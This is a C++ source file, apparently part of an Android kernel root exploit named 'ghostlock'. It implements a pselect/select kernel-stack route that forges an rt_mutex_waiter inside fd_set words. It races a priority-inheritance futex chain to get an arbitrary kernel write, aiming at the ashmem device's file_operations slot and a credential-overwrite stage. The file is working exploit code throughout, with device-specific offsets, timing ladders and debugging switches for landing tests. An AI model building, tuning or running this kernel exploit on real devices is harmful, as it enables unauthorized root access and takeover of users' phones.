#include "route/select_stack_route.h"

#include <unistd.h>

#include <utility>

using namespace ghostlock;

namespace ghostlock::route::select_stack {
    SelectStackRoute::SelectStackRoute(
        race::PiRace *race_context, const memory::WriteRequest *route_request,
        const profile::TargetProfile &profile_value,
        profile::SelectStackLayout route_layout,
        const std::array<int32_t, 3> &stdio_backup_value) noexcept
        : race(race_context),
          request(route_request),
          profile(profile_value),
          layout(route_layout) {
        for (size_t fd = 0; fd < stdio_backup.size(); fd++) {
            stdio_backup[fd] = support::BorrowedFd(stdio_backup_value[fd]);
        }
        /* The C version memset the whole context; zero the sets explicitly so a
   * destroy() before prepare() never tests uninitialized bits. */
        input_set.zero();
        output_set.zero();
        exception_set.zero();
        owned_input_set.zero();
        owned_output_set.zero();
        owned_exception_set.zero();
        status.code = ROUTE_RETRYABLE;
    }

    SelectStackRoute::SelectStackRoute(
        SelectStackRoute &&other) noexcept
        : race(other.race),
          request(other.request),
          profile(other.profile),
          layout(other.layout),
          input_set(other.input_set),
          output_set(other.output_set),
          exception_set(other.exception_set),
          owned_input_set(other.owned_input_set),
          owned_output_set(other.owned_output_set),
          owned_exception_set(other.owned_exception_set),
          pipe_read(std::move(other.pipe_read)),
          pipe_write(std::move(other.pipe_write)),
          block(std::move(other.block)),
          high_read(std::move(other.high_read)),
          block_borrows_pipe(other.block_borrows_pipe),
          selected_fds_installed(other.selected_fds_installed),
          consumer_stuck(other.consumer_stuck),
          calls(other.calls),
          successes(other.successes),
          select_result(other.select_result),
          select_errno(other.select_errno),
          status(other.status) {
        for (size_t fd = 0; fd < stdio_backup.size(); fd++) {
            stdio_backup[fd] = other.stdio_backup[fd];
        }
    }

    int32_t SelectStackRoute::fail(int32_t step, int32_t error_number) noexcept {
        status.step = step;
        status.error_number = error_number;
        return -1;
    }

    void SelectStackRoute::disarm() noexcept {
        race->consumer_go.store(0);
        if (race->consumer_inflight.load() != 0) {
            for (int32_t i = 0;
                 i < 2000 && race->consumer_inflight.load() != 0;
                 i++) {
                usleep(1000);
            }
            consumer_stuck = race->consumer_inflight.load() != 0;
        }
        status.kernel_disarmed = !consumer_stuck;
    }

    void SelectStackRoute::retain_for_process_lifetime() noexcept {
        /* A stuck consumer may still walk these descriptors, so none of them may be
   * closed: hand every owner's descriptor to the process lifetime. */
        (void) high_read.release_to_process_lifetime("pselect consumer stuck");
        if (!block_borrows_pipe) {
            (void) block.release_to_process_lifetime("pselect consumer stuck");
        }
        (void) pipe_read.release_to_process_lifetime("pselect consumer stuck");
        (void) pipe_write.release_to_process_lifetime("pselect consumer stuck");
        /* The dup2-installed descriptors stay open as well: selected_fds_installed
   * remains set and nothing below closes them. */
    }

    void SelectStackRoute::destroy() noexcept {
        for (size_t fd = 0; fd < stdio_backup.size(); fd++) {
            if (stdio_backup[fd].valid())
                dup2(stdio_backup[fd].get(), static_cast<int32_t>(fd));
        }
        if (consumer_stuck) {
            (void) fail(34, select_errno);
            status.code = ROUTE_DIRTY_FAILURE;
            retain_for_process_lifetime();
            return;
        }
        if (selected_fds_installed) {
            for (int32_t fd = 3; fd < PSELECT_ROUTE_NFDS; fd++) {
                if (owned_input_set.test(fd) || owned_output_set.test(fd) ||
                    owned_exception_set.test(fd)) {
                    /* The fd number may also be owned by the pipe/timerfd members: drop
         * that owner before closing so nothing is closed twice. */
                    if (pipe_read.get() == fd) (void) pipe_read.release();
                    if (pipe_write.get() == fd) (void) pipe_write.release();
                    if (block.get() == fd) (void) block.release();
                    if (high_read.get() == fd) (void) high_read.release();
                    close(fd);
                }
            }
            selected_fds_installed = 0;
        }
        high_read.reset();
        if (!block_borrows_pipe) block.reset();
        pipe_read.reset();
        pipe_write.reset();
        status.userspace_clean = 1;
        if (status.code != ROUTE_OK && status.kernel_disarmed) {
            status.code = ROUTE_FALLBACK_SAFE;
        }
    }
} // namespace ghostlock::route::select_stack

#if defined(__ANDROID__)
#include "common.h"
#include <cstdlib>

#include <array>
#include <ctime>
#include <iterator>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <sys/timerfd.h>

#include "kernel/target.h"
#include "session/exploit_session.hpp"

/* The two Multicast stamp buffers intentionally remain dynamic stack frames.
 * Their layout/order is device-verified and must not become heap-backed STL. */
#if defined(__clang__)
#pragma clang diagnostic ignored "-Wvla-cxx-extension"
#endif

#include "route/route_lifecycle.hpp"
#include "route/select_stack_route.h"
#include "route/tcp_zerocopy_route.h"

using namespace ghostlock;

namespace ghostlock::route {
    static double fops_elapsed_ms(struct timespec *ref) {
        return runtime_time::runtime_elapsed_ms(ref);
    }

    } // namespace ghostlock::route


namespace ghostlock::route {
    /* Public compatibility entry: lifecycle is now explicitly ordered while the
 * common route dispatcher remains scheduled for S14. */
    static uint32_t route_delay_usec(const select_stack::SelectStackRoute *context,
                                int32_t attempt) {
        if (!context->layout.compact_waiter.value_or(0)) {
            (void) attempt;
            /* Let select establish its frame and stamp the crafted waiter before
         * the PI walk fires. */
            return context->profile.select_enter_delay_us();
        }
        /* Compact retry walks a delay ladder (U01/SELECT-01, mirroring the
     * upstream 50d2b72 candidate list); the profile's enter delay seeds the
     * first attempt. The ladder stays native-side until a Select device can
     * validate a schema extension. */
        const uint32_t seed = context->profile.select_enter_delay_us();
        static constexpr std::array<uint32_t, 8> delays = {
            50000, 30000, 70000, 10000, 100000, 150000, 20000, 120000,
        };
        const uint32_t ladder = delays[static_cast<size_t>((attempt - 1) % 8)];
        return attempt == 1 && seed != 0 ? seed : ladder;
    }

    void fdset_put_word(fd_set *set, int32_t word, uint64_t value) {
        unsigned long *bits = reinterpret_cast<unsigned long *>(set);
        bits[word] = static_cast<unsigned long>(value);
    }

    uint64_t fdset_get_word(const fd_set *set, int32_t word) {
        const unsigned long *bits = reinterpret_cast<const unsigned long *>(set);
        return bits[word];
    }

    static int32_t pselect_words_per_set(void) {
        int32_t bits_per_word = static_cast<int32_t>(8 * sizeof(unsigned long));
        return (PSELECT_ROUTE_NFDS + bits_per_word - 1) / bits_per_word;
    }

    static int32_t pselect_put_global_word(
        fd_set *in, fd_set *out, fd_set *ex, int32_t words_per_set,
        int32_t global_word, uint64_t value) {
        if (global_word < 0) {
            return 0;
        }

        int32_t set_idx = global_word / words_per_set;
        int32_t word_idx = global_word % words_per_set;
        switch (set_idx) {
            case 0:
                fdset_put_word(in, word_idx, value);
                return 1;
            case 1:
                fdset_put_word(out, word_idx, value);
                return 1;
            case 2:
                fdset_put_word(ex, word_idx, value);
                return 1;
            default:
                return 0;
        }
    }

    static int32_t pselect_waiter_shift(const select_stack::SelectStackRoute *context) {
        /* GLK_SHIFT overrides the tuned shift for one pass.  The window reaches
         * only words_per_set (5) waiter words per fd_set and the three sets are
         * separate kernel-stack buffers, so a single call can never cover the
         * whole struct rt_mutex_waiter: with the profile shift (4) only
         * waiter+0x20..0x40 is reachable, i.e. tree_entry (0x00..0x10) is left
         * untouched and rt_mutex_dequeue() sees RB_EMPTY_NODE() and returns.
         * Two passes (shift 8 for the tree node, shift 4 for task/lock) fill it. */
        if (const char *ov = std::getenv("GLK_SHIFT"); ov != nullptr) {
            return static_cast<int32_t>(std::atoi(ov));
        }
        return session::g_exploit_session.profile.loaded()
                   ? context->layout.waiter_shift.value_or(0)
                   : kernel::PSELECT_WAITER_WORD_SHIFT;
    }

    static void pselect_put_waiter_word(
        select_stack::SelectStackRoute *context, int32_t words_per_set,
        int32_t waiter_word, uint64_t value, const char *name) {
        int32_t global_word = pselect_waiter_shift(context) + waiter_word;
        int32_t placed = pselect_put_global_word(
            context->input_set.raw(), context->output_set.raw(),
            context->exception_set.raw(),
            words_per_set, global_word, value);
        if (!placed) {
            pr_warning("pselect cannot place %s waiter_word=%d global_word=%d "
                       "words_per_set=%d nfds=%d\n",
                       name, waiter_word, global_word, words_per_set,
                       PSELECT_ROUTE_NFDS);
        }
    }

    static void open_selected_fds(
        fd_set *in, fd_set *out, fd_set *ex, int32_t read_fd, int32_t write_fd) {
        /* every bit lands on the read end so select/pselect parks the full window */
        (void) write_fd;
        int32_t high_read = fcntl(read_fd, F_DUPFD, PSELECT_ROUTE_NFDS + 32);
        if (high_read < 0) {
            pr_warning("pselect F_DUPFD read errno=%d\n", errno);
            return;
        }
        for (int32_t fd = 0; fd < PSELECT_ROUTE_NFDS; fd++) {
            if (FD_ISSET(fd, in) || FD_ISSET(fd, out) || FD_ISSET(fd, ex)) {
                dup2(high_read, fd);
            }
        }
        close(high_read);
        dup2(read_fd, PSELECT_ROUTE_NFDS - 1);
        FD_SET(PSELECT_ROUTE_NFDS - 1, ex);
    }

    static std::array<int32_t, 3> standard_io_backup = {-1, -1, -1};

    void reserve_standard_io(void) {
        for (int32_t fd = 0; fd < static_cast<int32_t>(standard_io_backup.size()); fd++) {
            if (standard_io_backup[static_cast<size_t>(fd)] >= 0) continue;
            int32_t backup = fcntl(fd, F_DUPFD, PSELECT_ROUTE_NFDS + 64);
            if (backup < 0) {
                pr_warning("standard io backup failed fd=%d errno=%d\n", fd, errno);
            } else {
                standard_io_backup[static_cast<size_t>(fd)] = backup;
            }
        }
    }

    static void restore_standard_io(const std::array<support::BorrowedFd, 3> &backup) {
        for (size_t fd = 0; fd < backup.size(); fd++) {
            if (!backup[fd].valid()) continue;
            dup2(backup[fd].get(), static_cast<int32_t>(fd));
        }
    }

    static void select_stack_build_fdsets(select_stack::SelectStackRoute *context) {
        select_stack::FdSet *in = &context->input_set;
        select_stack::FdSet *out = &context->output_set;
        select_stack::FdSet *ex = &context->exception_set;
        const memory::WriteRequest *request = context->request;
        in->zero();
        out->zero();
        ex->zero();

        int32_t words_per_set = pselect_words_per_set();
        int32_t compact = context->layout.compact_waiter.value_or(0);

        struct pselect_waiter_word {
            int32_t word;
            uint64_t value;
            const char *name;
        };

        if (compact) {
            /* 6.1 compact write route (Root-My-Pixel-Payloads src/61/fops.c): tree/pi parents carry
         * the write value, children the write target; waiter->task is the
         * payload fake_task (planted fields for the PI walk). */
            /* NOP-AN00 (5.10) erase algebra. __rb_change_child() writes
             * parent->rb_right when parent->rb_left != old, so with
             * parent = target - 8 the store lands exactly at *target and the
             * value has to ride rb_left (the !child arm's tmp).  The upstream
             * 6.1 table put the value in rb_parent_color and the target in
             * rb_left, which is a no-op on this kernel: pc = 0 makes
             * change_child() write the lock's root instead. */
            const uint64_t write_pc =
                    static_cast<uint64_t>(request->target) - 8ULL;
            const uint64_t write_value =
                    request->mode == memory::WriteMode::Credential
                        ? static_cast<uint64_t>(session::g_exploit_session.heap.current.fake_fops)
                        : 0ULL;
            /* GLK_CLEAN: panic-free shape derived from __rb_erase_augmented().
             *
             * The chain always runs   rt_mutex_dequeue(lock, waiter)  followed
             * by  rt_mutex_enqueue(lock, waiter)  (rtmutex.c:680/704), so the
             * erase must leave a tree the re-enqueue can walk.  Take the !tmp
             * arm with pc = P|1 (P = a zero .bss window): __rb_parent(pc) == 0,
             * so __rb_change_child() stores the child into root->rb_node and the
             * erase ends with rebalance == NULL and no further dereference.
             * With child == 0 the root becomes empty; the re-enqueue then inserts
             * our node into that (fake) lock window, and lock->owner == 0 makes
             * the chain take the !rt_mutex_owner() early return before any
             * fake task, pi_waiters or scheduler field is touched.
             *
             * The write itself is the !tmp-arm store of pc into *T
             * (T = tree.rb_left).  The wake_up_process() on the new top waiter
             * targets INIT_TASK, whose state is TASK_RUNNING, so ttwu returns
             * without touching any runqueue.
             *
             * STATUS: UNVERIFIED EXPERIMENT.  The one on-device run that used
             * it panicked, but that run was not a controlled test: this kernel
             * has no writable selinux_enforcing, so the only live stage is W2
             * (WriteMode::Credential), whose payload keeps pi_tree pointing at
             * request->target - 8 / fake_fops, and the cred stage runs its own
             * post-write logic.  Do not treat GLK_CLEAN as a fix; it only
             * isolates the tree shape for a later, clean experiment. */
            const bool clean = std::getenv("GLK_CLEAN") != nullptr;
            const auto clean_alias = [](uint64_t image_off) {
                return static_cast<uint64_t>(
                        session::g_exploit_session.addresses.data_alias(
                                ::ghostlock::target::address::kImageTextBase + image_off));
            };
            /* The arbitrary write is __rb_change_child()'s root store, and the
             * root lives at lock + 8 (offsets of struct rb_root_cached inside
             * struct rt_mutex: rb_root @0x08, rb_leftmost @0x10, owner @0x18).
             * So T must be lock + 8; both live in an all-zero .bss window so the
             * chain's trylock, its top-waiter probe and its final
             * !rt_mutex_owner() early return all see zeros. */
            /* Point the root store at the ashmem miscdevice's fops slot: the
             * value planted there is R = fake_fops (a page we control), which is
             * exactly step L2b of the reference flow -- afterwards
             * open("/dev/ashmem") installs our table as file->f_op.  The lock
             * window sits 8 bytes before the slot so root->rb_node == the slot. */
            /* With GLK_CLEAN_POISON the lock must be the all-zero .bss window:
             * the ashmem slot's preceding word is not zero at runtime, so
             * raw_spin_trylock(&lock->wait_lock) would fail and the chain would
             * spin in its retry loop without ever reaching rt_mutex_dequeue(). */
            /* GLK_LOCK_ZERO forces the all-zero .bss window; the default aims at
             * the ashmem miscdevice fops slot (lock + 8 == the slot), which is
             * only usable if the .data word before the slot is zero at runtime
             * (that word is rt_mutex.wait_lock and raw_spin_trylock() reads it). */
            /* GLK_SWEEP=<hex,hex,...>: one candidate .data image offset per
             * attempt.  Combined with GLK_CLEAN_POISON this is a landing sweep:
             * a fault means raw_spin_trylock(lock->wait_lock) succeeded and the
             * erase really ran on our node for that candidate, i.e. the slot is
             * a usable write anchor ([T-8]/[T+8]/[T+0x10] are zero at runtime). */
            uint64_t sweep_off = 0;
            if (const char *sw = std::getenv("GLK_SWEEP"); sw != nullptr) {
                int32_t want = 0;
                if (const char *ai = std::getenv("GLK_SWEEP_IDX"); ai != nullptr) {
                    want = static_cast<int32_t>(std::atoi(ai));
                }
                /* Wrap around so a single-entry list repeats for every attempt
                 * (the device dies after ~7 spray rounds, so a sweep must fit in
                 * one window or be pinned to one candidate). */
                int32_t count = 1;
                for (const char *q2 = sw; *q2 != 0; q2++) {
                    if (*q2 == ',') {
                        count++;
                    }
                }
                const int32_t pick = (count > 0) ? (want % count) : 0;
                int32_t idx = 0;
                const char *cur = sw;
                while (*cur != 0) {
                    char *end = nullptr;
                    const uint64_t v = static_cast<uint64_t>(std::strtoull(cur, &end, 16));
                    if (idx == pick) {
                        sweep_off = v;
                        break;
                    }
                    idx++;
                    if (end == cur) {
                        break;
                    }
                    cur = (*end == ',') ? end + 1 : end;
                }
            }
            const uint64_t clean_lock =
                    sweep_off != 0 ? clean_alias(sweep_off - 8ULL)
                    : std::getenv("GLK_LOCK_ZERO") != nullptr
                        ? clean_alias(0x03d2e808ULL)
                        : clean_alias(static_cast<uint64_t>(
                                              ::ghostlock::kernel::ASHMEM_MISC_FOPS_OFF) - 8ULL);
            const uint64_t clean_target = clean_lock + 8ULL;
            /* R: a second all-zero window.  The erase stores pc (1) into R,
             * which paints it black, and the following rt_mutex_enqueue() then
             * walks into R, finds zero children and inserts our node there. */
            /* R doubles as "the value we plant" and "the node the re-enqueue
             * walks": it must be writable, its first qword becomes 1 (black),
             * its children must be zero.  fake_fops satisfies all three. */
            /* GLK_CLEAN_POISON replaces the planted value with an unmapped,
             * non-canonical address.  The !tmp arm's second store is
             * child->__rb_parent_color = pc, i.e. a write to R, so if the chain
             * really walks this waiter the kernel faults (and the handset
             * reboots).  Surviving means the erase never touched our node --
             * a landing test that needs no readable target. */
            /* R is both the value planted at T and the node the follow-up
             * rt_mutex_enqueue() walks, so its +0x08/+0x10 must be zero or the
             * walk descends into whatever the payload page holds (measured: the
             * device faults even with a benign value).  GLK_CLEAN_ZEROVAL pins R
             * to an all-zero .bss window, which makes the walk terminate. */
            const uint64_t clean_value =
                    std::getenv("GLK_CLEAN_POISON") != nullptr
                        ? 0xdead000000001000ULL
                    : std::getenv("GLK_CLEAN_ZEROVAL") != nullptr
                        ? clean_alias(0x03d2e908ULL)
                        : static_cast<uint64_t>(
                                  session::g_exploit_session.heap.current.fake_fops);
            /* Put the value in rb_right and leave rb_left NULL: that selects
             * the !tmp arm, which calls __rb_change_child(node, child, parent)
             * directly and never runs __rb_erase_color(). */
            struct pselect_waiter_word words[] = {
                {2, clean ? 1ULL : write_pc, "tree_pc"},
                {3, clean ? clean_value : write_value, "tree_right"},
                {4, clean ? 0ULL : 0ULL, "tree_left"},
                /* GLK_PITREE_NULL zeroes the pi_tree node: rb_parent(NULL)
                 * makes __rb_change_child() store into
                 * init_task->pi_waiters.rb_node instead of our target, which
                 * keeps the write harmless and skips any rb_next() walk. */
                {5, (clean || std::getenv("GLK_PITREE_NULL") != nullptr) ? 0ULL : write_pc,
                 "pi_pc"},
                {6, (clean || std::getenv("GLK_PITREE_NULL") != nullptr) ? 0ULL : write_value,
                 "pi_right"},
                {7, 0, "pi_left"},
                /* L3 of the staged plan: the stamped waiter points at
                 * INIT_TASK, not at a page-resident fake task.  The chain's
                 * next hop then runs on real task_struct memory, where
                 * pi_blocked_on == 0 terminates the walk, so none of the
                 * fake task's scheduler fields ever get dereferenced.
                 * GLK_POISON still poisons it to prove the stamp is live. */
                {8, (std::getenv("GLK_POISON") != nullptr
                        ? 0xdead0000dead0000ULL
                        : static_cast<uint64_t>(session::g_exploit_session.addresses.
                              data_alias(ghostlock::profile::init_task()))),
                 "task"},
                /* lock keeps pointing at the writable payload page (the erase
                 * itself writes rb_node/rb_leftmost there, so a read-only zero
                 * page would fault).  Termination comes from lock->owner == 0
                 * instead: the chain sees no owner and bails out, while the
                 * requeue rollback still runs rt_mutex_dequeue() -> the write. */
                {9, clean ? clean_lock
                          : (session::g_exploit_session.heap.current.fake_lock), "lock"},
                {10, clean ? 0ULL
                           : ((static_cast<uint64_t>(kernel::FAKE_WAITER_PRIO) << 32) | 3),
                 "wake_prio"},
                /* 5.10: word 11 lands on rt_mutex_waiter.prio (0x48).  Keep it
                 * equal to the fake task priority so the PI chain needs no
                 * rt_mutex_setprio() on our uninitialised fake task. */
                {11, clean ? 139ULL
                          : (std::getenv("GLK_PRIO0") != nullptr
                                  ? 0ULL
                                  : static_cast<uint64_t>(kernel::FAKE_TASK_PRIO)),
                 "deadline/prio"},
                {12, 0, "ww_ctx"},
            };
            /* GLK_NO_STAMP bisects the failure: with no stamping at all the
             * pselect only runs (and the requeue/rollback still happens), so a
             * panic here means the trigger rather than the fake objects. */
            if (std::getenv("GLK_NO_STAMP") != nullptr) {
                return;
            }
            for (size_t i = 0; i < std::size(words); i++) {
                struct pselect_waiter_word *w = &words[i];
                pselect_put_waiter_word(context, words_per_set,
                                        w->word, w->value, w->name);
            }
        } else {
            /* 6.6 rt_mutex_waiter with rb_node tree/pi_tree */
            struct pselect_waiter_word words[] = {
                {2, 0, "tree_pc"},
                {3, 0, "tree_right"},
                {4, 0, "tree_left"},
                {5, 1, "tree_prio"},
                {6, 0, "tree_deadline"},
                {7, 0, "pi_parent"},
                {8, 0, "pi_right"},
                {9, 0, "pi_left"},
                {10, 1, "pi_prio"},
                {11, 0, "pi_deadline"},
                {12, (session::g_exploit_session.heap.current.fake_task), "task"},
                {13, (session::g_exploit_session.heap.current.fake_lock), "lock"},
                {14, 3, "wake_state"},
            };
            for (size_t i = 0; i < std::size(words); i++) {
                struct pselect_waiter_word *w = &words[i];
                pselect_put_waiter_word(context, words_per_set,
                                        w->word, w->value, w->name);
            }
        }
    }
} // namespace ghostlock::route

namespace ghostlock::route::select_stack {
    int32_t SelectStackRoute::prepare() noexcept {
        if (!(session::g_exploit_session.heap.current.base) || !(session::g_exploit_session.heap.current.fake_lock) || !
            (session::g_exploit_session.
                heap.current.fake_fops)) {
            pr_warning("pselect route missing kernel page base=%016zx lock=%016zx "
                       "fops=%016zx\n", (session::g_exploit_session.heap.current.base),
                       (session::g_exploit_session.heap.current.fake_lock),
                       (session::g_exploit_session.heap.current.fake_fops));
            return fail(30, 0);
        }
        int32_t fds[2];
        if (pipe(fds) != 0) {
            return fail(31, errno);
        }
        pipe_read.reset(fds[0]);
        pipe_write.reset(fds[1]);

        /* Both routes park on a never-ready timerfd: the waiter must stay stale
     * on the pselect stack for the whole consumer window. */
        block.reset(static_cast<int32_t>(syscall(SYS_timerfd_create, CLOCK_MONOTONIC, TFD_CLOEXEC)));
        if (!block.valid()) {
            pr_warning("pselect timerfd_create failed errno=%d; using pipe read end\n",
                       errno);
            block_borrows_pipe = 1;
        }
        high_read.reset(fcntl(block_fd(), F_DUPFD_CLOEXEC, PSELECT_ROUTE_NFDS + 16));
        if (!high_read.valid()) {
            pr_warning("pselect F_DUPFD read errno=%d\n", errno);
            return fail(32, errno);
        }

        route::select_stack_build_fdsets(this);
        pr_info("pselect route setup shift=%d page=%016zx "
                "fake_lock=%016zx fake_w0=%016zx fake_task=%016zx "
                "in0=%016llx in3=%016llx out0=%016llx ex0=%016llx "
                "ex1=%016llx ex2=%016llx ex3=%016llx\n",
                route::pselect_waiter_shift(this),
                (session::g_exploit_session.heap.current.base), (session::g_exploit_session.heap.current.fake_lock),
                (session::g_exploit_session.heap.current.fake_w0), (session::g_exploit_session.heap.current.fake_task),
                (unsigned long long) route::fdset_get_word(input_set.raw(), 0),
                (unsigned long long) route::fdset_get_word(input_set.raw(), 3),
                (unsigned long long) route::fdset_get_word(output_set.raw(), 0),
                (unsigned long long) route::fdset_get_word(exception_set.raw(), 0),
                (unsigned long long) route::fdset_get_word(exception_set.raw(), 1),
                (unsigned long long) route::fdset_get_word(exception_set.raw(), 2),
                (unsigned long long) route::fdset_get_word(exception_set.raw(), 3));

        /* The route may replace low fds, including stdout and stderr. */
        route::open_selected_fds(input_set.raw(), output_set.raw(), exception_set.raw(),
                                 high_read.get(), pipe_write.get());
        owned_input_set = input_set;
        owned_output_set = output_set;
        owned_exception_set = exception_set;
        high_read.reset();
        selected_fds_installed = 1;
        return 0;
    }

    route::RouteStatus SelectStackRoute::execute() noexcept {
        struct timespec route_t0;
        clock_gettime(CLOCK_MONOTONIC, &route_t0);

        /* Compact retries rebuild the payload page between attempts (U01/SELECT-01,
     * mirroring upstream 50d2b72): a lost race clobbers the page, so every
     * attempt resprays and re-derives fake_* before rebuilding the fd_sets.
     * The consumer handshake advances consumer_go per attempt so the trigger
     * is seen as a new sequence. */
        /* One attempt per stage: every attempt re-runs the full KernelSnitch spray,
 * and on this device the accumulated spray state kills the kernel before
 * the retry ladder is useful. */
        const int32_t attempts = 1;
        int32_t calls_total = 0;
        int32_t successes_total = 0;

        for (int32_t attempt = 1; attempt <= attempts; attempt++) {
            if (attempt > 1) {
                const uintptr_t rebuilt = support::prepare_good_kernel_page(*request);
                if (!rebuilt || !(session::g_exploit_session.heap.current.fake_lock) ||
                    !(session::g_exploit_session.heap.current.fake_fops)) {
                    pr_warning("pselect retry page prepare failed attempt=%d\n", attempt);
                    (void) fail(35, errno);
                    break;
                }
                route::select_stack_build_fdsets(this);
                route::open_selected_fds(input_set.raw(), output_set.raw(),
                                         exception_set.raw(), block_fd(), pipe_write.get());
                owned_input_set = input_set;
                owned_output_set = output_set;
                owned_exception_set = exception_set;
            }

            race->consumer_calls.store(0);
            race->consumer_success.store(0);
            race->consumer_stop.store(0);
            uint32_t delay_usec = route::route_delay_usec(this, attempt);
            race->route_delay_usec.store(delay_usec);
            race->consumer_go.store(attempt);

            /* The W2 retry loop invokes this route once per attempt and every
             * invocation has attempt == 1, so the sweep index lives in the
             * environment instead of a new mutable global: read it here, bump it
             * at the end of execute(). */
            pr_info("pselect pre-select attempt=%d/%d compact=%d +%.0fms\n",
                    attempt, attempts, layout.compact_waiter.value_or(0),
                    route::fops_elapsed_ms(&route_t0));
            errno = 0;
            if (layout.compact_waiter.value_or(0)) {
                uint32_t timeout_us = profile.select_timeout_us();
                struct timespec ts = {
                    .tv_sec = timeout_us / 1000000,
                    .tv_nsec = (long) (timeout_us % 1000000) * 1000,
                };
                select_result = pselect(
                    PSELECT_ROUTE_NFDS, input_set.raw(), output_set.raw(),
                    exception_set.raw(), &ts, nullptr);
            } else {
                uint32_t timeout_us = profile.select_timeout_us();
                struct timeval timeout = {
                    .tv_sec = timeout_us / 1000000,
                    .tv_usec = timeout_us % 1000000,
                };
                select_result = select(
                    PSELECT_ROUTE_NFDS, input_set.raw(), output_set.raw(),
                    exception_set.raw(), &timeout);
            }
            select_errno = errno;
            route::restore_standard_io(stdio_backup);
            if (std::getenv("GLK_TWO_PASS") != nullptr) {
                /* Second pass at shift 8: tree_entry.rb_parent_color(0x00),
                 * rb_right(0x08), rb_left(0x10) and pi_tree.rs_parent(0x18).
                 * Same call depth as the first pass, so the kernel-stack copy of
                 * the fd_sets lands on the same stale waiter frame. */
                (void) setenv("GLK_SHIFT", "8", 1);
                route::select_stack_build_fdsets(this);
                errno = 0;
                if (layout.compact_waiter.value_or(0)) {
                    uint32_t timeout_us2 = profile.select_timeout_us();
                    struct timespec ts2 = {
                        .tv_sec = timeout_us2 / 1000000,
                        .tv_nsec = (long) (timeout_us2 % 1000000) * 1000,
                    };
                    select_result = pselect(
                        PSELECT_ROUTE_NFDS, input_set.raw(), output_set.raw(),
                        exception_set.raw(), &ts2, nullptr);
                }
                route::restore_standard_io(stdio_backup);
                (void) unsetenv("GLK_SHIFT");
                pr_info("pselect pass2 shift=8 tree_pc=%016llx tree_right=%016llx "
                        "tree_left=%016llx ret=%d\n",
                        (unsigned long long) route::fdset_get_word(exception_set.raw(), 0),
                        (unsigned long long) route::fdset_get_word(exception_set.raw(), 1),
                        (unsigned long long) route::fdset_get_word(exception_set.raw(), 2),
                        select_result);
            }
            pr_info("pselect post-select attempt=%d/%d compact=%d +%.0fms ret=%d\n",
                    attempt, attempts, layout.compact_waiter.value_or(0),
                    route::fops_elapsed_ms(&route_t0), select_result);
            race->consumer_go.store(0);

            const int32_t calls = race->consumer_calls.load();
            const int32_t successes = race->consumer_success.load();
            calls_total += calls;
            successes_total += successes;
            if (calls > 0 && successes > 0) {
                status.code = ROUTE_OK;
                status.step = 0;
                status.error_number = 0;
                break;
            }
            (void) fail(33, select_errno);
        }
        calls = calls_total;
        successes = successes_total;
        if (std::getenv("GLK_SWEEP_IDX") != nullptr) {
            const int32_t done = static_cast<int32_t>(
                    std::atoi(std::getenv("GLK_SWEEP_IDX")));
            char next[16];
            (void) snprintf(next, sizeof(next), "%d", done + 1);
            (void) setenv("GLK_SWEEP_IDX", next, 1);
        }
        return status;
    }
} // namespace ghostlock::route::select_stack

namespace ghostlock::route {
    route::RouteStatus do_pselect_fake_lock_route(const memory::WriteRequest *request) {
        /* U01/SELECT-01: SelectStackRoute::execute() now retries compact routes
     * four times, rebuilding the payload page and fd_sets per attempt and
     * advancing the consumer handshake. The delay ladder and the attempt
     * count stay native-side until a Select device can validate a
     * profile-schema extension; the profile still owns the timeout. */
        select_stack::SelectStackRoute context(
            &session::g_exploit_session.race, request, session::g_exploit_session.profile,
            session::g_exploit_session.profile.select_stack_layout(),
            standard_io_backup);
        const route::RouteStatus status = run_route_lifecycle(context);
        if (context.status.code == ROUTE_DIRTY_FAILURE &&
            context.status.step == 34) {
            pr_error("pselect consumer still inflight; leaking route fds\n");
        }

        pr_info("pselect route done calls=%d success=%d status=%d clean=%d/%d "
                "step=%d errno=%d\n", context.calls, context.successes,
                context.status.code, context.status.userspace_clean,
                context.status.kernel_disarmed, context.status.step,
                context.status.error_number);
        return status;
    }
} // namespace ghostlock::route
#endif // __ANDROID__


